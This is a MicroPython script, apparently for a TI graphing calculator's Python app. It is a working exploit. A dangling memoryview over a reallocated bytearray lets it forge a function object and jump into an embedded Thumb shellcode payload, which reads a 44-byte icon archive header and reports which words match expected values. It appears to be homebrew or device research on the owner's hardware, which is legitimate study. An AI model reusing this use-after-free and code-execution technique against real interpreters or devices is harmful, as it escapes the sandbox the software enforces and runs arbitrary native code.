# Read the 44-byte icon Archive header; no flash writes.
# Generated from a native Thumb payload. Send the generated .py through
# TI Connect Evo as a Python program, then run it from the Python app.
import gc

def read32(buf, off):
    return (buf[off] | (buf[off + 1] << 8) |
            (buf[off + 2] << 16) | (buf[off + 3] << 24))

def write32(buf, off, value):
    buf[off] = value & 255
    buf[off + 1] = (value >> 8) & 255
    buf[off + 2] = (value >> 16) & 255
    buf[off + 3] = (value >> 24) & 255

a = bytearray(32)
v = memoryview(a)
a.extend(bytearray(1024))
gc.collect()

def entry():
    return 7

base = id(entry)
if read32(v, 0) != id(type(entry)):
    print('LAYOUT MISMATCH')
else:
    # Reserve the remainder of the reclaimed 32-byte block before allocating
    # the payload, so the view cannot overwrite the payload object itself.
    spacer = bytearray(0)
    payload = bytearray(b'\x70\xb5\x0b\x48\x01\x68\x0b\x4a\x91\x42\x0f\xd1\x0a\x48\x01\x68\x0a\x4a\x91\x42\x0a\xd1\x0a\x4c\x39\xa5\x0b\x26\x54\xf8\x04\x0b\x45\xf8\x04\x0b\x01\x3e\xf9\xd1\x55\x20\x70\xbd\x59\x20\x70\xbd\x04\x25\x38\x00\x00\x25\x00\xf0\x5c\x4a\x38\x00\xf0\xb5\x8d\xb0\xe8\x24\xfc\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00')
    # 32-bit MicroPython 1.13 object layout, OS 7.1.0.4421.
    # ldr r3,[r0,#12]; ldr r3,[r3,#12]; adds r3,#1; bx r3
    v[24] = 0xc3
    v[25] = 0x68
    v[26] = 0xdb
    v[27] = 0x68
    v[28] = 0x01
    v[29] = 0x33
    v[30] = 0x18
    v[31] = 0x47
    write32(v, 12, id(payload))
    write32(v, 16, (base + 24) | 1)
    write32(v, 0, base)
    result = entry()
    expected = (591746098, 255, 0, 17, 4096, 8, 12, 3892504584, 3892373518, 3893356559, 0)
    matching = 0
    blank = 0
    other = 0
    if result == 42:
        for i in range(11):
            actual = read32(payload, 256 + 4 * i)
            if actual == expected[i]:
                matching |= 1 << i
            if actual == 0xffffffff:
                blank |= 1 << i
            if actual != expected[i] and actual != 0xffffffff:
                other |= 1 << i
    print('ICONHEAD', result, hex(matching), hex(blank), hex(other))
